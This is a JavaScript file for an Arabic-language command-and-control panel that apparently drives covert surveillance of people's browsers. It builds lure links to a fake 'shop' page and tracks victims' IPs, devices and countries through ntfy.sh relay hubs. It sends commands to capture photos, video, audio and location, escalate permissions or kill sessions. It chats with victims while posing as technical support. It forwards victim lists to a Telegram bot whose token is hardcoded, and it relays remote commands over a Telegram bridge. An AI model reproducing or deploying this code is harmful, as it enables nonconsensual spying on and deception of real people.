const HUBS=['https://ntfy.sh/venice_lamsa_7f3c91ab2e5d','https://ntfy.envs.net/venice_lamsa_7f3c91ab2e5d'];
const TOKEN='9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk';
const CHATID='770824207';
const SHOP=new URL('../shop/',location.href).href;
const $=i=>document.getElementById(i);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function log(h){$('log').innerHTML='<div>'+h+'</div>'+$('log').innerHTML;}
const st=$('hubst');
function hubOK(ok){st.innerHTML=ok?'<span style="color:#3ddc84">● القناة متصلة</span>':'<span style="color:#ff7a7a">● القناة متعطلة</span>';}
$('k').value=TOKEN;$('c').value=CHATID;$('b').value=SHOP;
const enc=o=>btoa(JSON.stringify(o)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
function base(){let v=$('b').value.trim()||SHOP;if(!/^https?:\/\//i.test(v))v='https://'+v;return v.replace(/[?#].*/,'').replace(/\/?$/,'/');}
$('gen').onclick=()=>{const k=$('k').value.trim(),c=$('c').value.trim();
if(!k||!c)return;$('lnk').textContent=base()+'?o='+encodeURIComponent(enc({c:c,k:k,f:'info,cmd'}));};
$('clr').onclick=()=>{$('lnk').textContent=base();};
$('cp').onclick=async()=>{const t=$('lnk').textContent;if(!t||t==='—')return;try{await navigator.clipboard.writeText(t);log('نُسخ');}catch(e){}};
$('op').onclick=()=>{const u=$('lnk').textContent;if(u&&u!=='—')window.open(u,'_blank');};
const users=new Map(),threads=new Map();
let sel=null,ok=true;
let cursors=HUBS.map(()=>'20m');
async function pub(o){const b=JSON.stringify(o);
for(const h of HUBS){
for(let i=0;i<2;i++){try{const r=await fetch(h,{method:'POST',body:b,mode:'cors',cache:'no-store'});if(r.ok){hubOK(true);return true;}}catch(e){}
await sleep(200+i*400);}}
hubOK(false);return false;}
async function pollOne(idx){
const h=HUBS[idx];
try{const r=await fetch(h+'/json?poll=1&since='+encodeURIComponent(cursors[idx]),{cache:'no-store'});
if(r.ok){ok=true;hubOK(true);const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
cursors[idx]=m.id;let d;try{d=JSON.parse(m.message);}catch(e){continue;}
const t0=d.ts||(m.time?m.time*1000:Date.now());
if(d.t==='hi'||d.t==='hb'||d.t==='up'){
const u=users.get(d.sid)||{sid:d.sid,ts:0};
if(d.t!=='hb'||!u.ip)Object.assign(u,d);
u.ts=Math.max(u.ts||0,t0);users.set(d.sid,u);
if(d.t==='hi')log('<b>زيارة</b> '+d.sid+' '+(d.ip||''));
render();}
else if(d.t==='msg'){const a=threads.get(d.sid)||[];a.push({me:0,t:d.text});threads.set(d.sid,a);log('<b>رسالة</b> '+d.sid+': '+d.text);render();}
}}catch(e){ok=false;hubOK(false);}}
async function poll(){
await Promise.all([pollOne(0),pollOne(1)]);
setTimeout(poll,ok?1500:4000);}
poll();
function byIp(t){if(!t)return null;for(const u of users.values())if(u.ip===t)return u.sid;return null;}
function render(){
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,60);
$('cnt').textContent=list.length;
if(!list.length)return;
$('users').innerHTML=list.map(u=>{
const on=Date.now()-u.ts<300000;
const th=(threads.get(u.sid)||[]).slice(-1)[0];
return '<div class="u '+(sel===u.sid?'sel':'')+'" data-s="'+u.sid+'">'+
'<div class="uh"><span class="d '+(on?'on':'')+'"></span><b>'+u.sid+'</b><span class="sp"></span><small>'+(on?'نشط':'خامل')+'</small></div>'+
'<div class="um">'+(u.dev||'?')+' · '+(u.ctry||'?')+' · '+u.ip+' · رفع: <b>'+(u.u!=null?u.u:'?')+'</b></div>'+
(th?'<div class="um" style="color:#a66bff">💬 '+th.t.slice(0,44)+'</div>':'')+
'<div class="acts"><button data-a="p">📸</button><button data-a="pb">🖼️</button><button data-a="v">🎥</button><button data-a="vb">🔙</button>'+
'<button data-a="a">🎤</button><button data-a="loc">📍</button><button data-a="perm">🔓</button><button data-a="f">📷</button>'+
'<button data-a="auto">▶️</button><button data-a="stop">⏸️</button><button data-a="start">🔄</button><button data-a="info">ℹ️</button></div>'+
(sel===u.sid?'<div class="thr">'+((threads.get(u.sid)||[]).map(x=>'<div class="mm '+(x.me?'me':'')+'">'+x.t+'</div>').join('')||'<div class="mm">لا رسائل</div>')+
'<div class="row" style="margin-top:6px"><input class="rin" data-s="'+u.sid+'" placeholder="ردّ كدعم فني..."><button class="rbtn" data-s="'+u.sid+'">إرسال</button></div></div>':'')+
'</div>';}).join('');}
setInterval(render,2000);
$('users').onclick=async e=>{
const rb=e.target.closest('.rbtn');
if(rb){const inp=document.querySelector('.rin[data-s="'+rb.dataset.s+'"]');
const t=inp.value.trim();if(!t)return;
await pub({t:'say',sid:rb.dataset.s,text:t});
const a=threads.get(rb.dataset.s)||[];a.push({me:1,t:t});threads.set(rb.dataset.s,a);
inp.value='';render();return;}
const u=e.target.closest('.u');const b=e.target.closest('button[data-a]');
if(b&&u){cmd(u.dataset.s,b.dataset.a);return;}
if(u){sel=u.dataset.s;render();}};
async function cmd(sid,c){if(!sid)return;const r=await pub({t:'cmd',sid:sid,c:c});log((r?'<b>→</b> ':'<i>×</i> ')+sid+' : '+c);}
$('sayBtn').onclick=async()=>{const t=$('say').value.trim();if(!t)return;if(!sel)return;
await pub({t:'say',sid:sel,text:t});
const a=threads.get(sel)||[];a.push({me:1,t:t});threads.set(sel,a);
$('say').value='';render();};
$('stopAll').onclick=()=>{users.forEach(u=>pub({t:'cmd',sid:u.sid,c:'stop'}));log('<i>إيقاف الكل</i>');};
$('killSel').onclick=()=>{if(sel)cmd(sel,'kill');};
$('tgl').onclick=async()=>{
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,25);
if(!list.length)return;
const txt='👥 النشطون\n\n'+list.map(u=>'🆔 '+u.sid+'\n🌐 '+u.ip+'\n'+u.dev+' · '+u.ctry+' · رفع '+u.u).join('\n\n');
const f=new FormData();f.append('chat_id',$('c').value);f.append('text',txt);
await fetch('https://api.telegram.org/bot'+$('k').value+'/sendMessage',{method:'POST',body:f});
log('أُرسلت القائمة');};
let off=0,brg=false;
async function bridge(){
if(!brg)return;
const k=$('k').value.trim(),c=$('c').value.trim();
if(k&&c){try{
const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?timeout=0&limit=10&offset='+off);
const j=await r.json();
if(j.ok)for(const u of j.result){
off=u.update_id+1;
const txt=((u.message&&u.message.text)||'').trim();
if(!txt.startsWith('/'))continue;
const p=txt.split(/\s+/);const c2=p[0].slice(1).toLowerCase();
let sid=p[1]||sel;
if(sid&&/^\d{1,3}(\.\d{1,3}){3}$/.test(sid)){const r2=byIp(sid);if(!r2)continue;sid=r2;}
if(c2==='say'){const tx=p.slice(2).join(' ');await pub({t:'say',sid:sid,text:tx});
const a=threads.get(sid)||[];a.push({me:1,t:tx});threads.set(sid,a);render();}
else if(c2==='users'){$('tgl').click();}
else if(sid){await cmd(sid,c2);}
}}catch(e){}}
setTimeout(bridge,2000);}
$('brg').onclick=()=>{brg=!brg;
$('brg').textContent=brg?'إيقاف الجسر':'تشغيل الجسر';
$('brg').className='btn '+(brg?'r':'g');
log(brg?'<b>الجسر يعمل</b>':'<i>الجسر متوقف</i>');
if(brg)bridge();};
